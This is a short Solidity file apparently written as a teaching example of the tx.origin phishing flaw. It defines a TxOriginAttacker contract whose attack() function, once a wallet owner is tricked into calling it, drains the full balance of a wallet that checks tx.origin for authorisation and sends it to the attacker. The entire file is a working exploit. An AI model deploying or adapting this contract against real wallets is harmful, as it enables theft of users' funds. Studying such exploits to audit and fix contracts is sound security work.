
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface ITxOriginWallet {
    function transferTo(address payable to, uint256 amount) external;
}

contract TxOriginAttacker {
    ITxOriginWallet public wallet;
    address payable public attacker;

    constructor(address payable _wallet) {
        wallet = ITxOriginWallet(_wallet);
        attacker = payable(msg.sender);
    }

    function attack() external {
        wallet.transferTo(attacker, address(wallet).balance);
    }
}
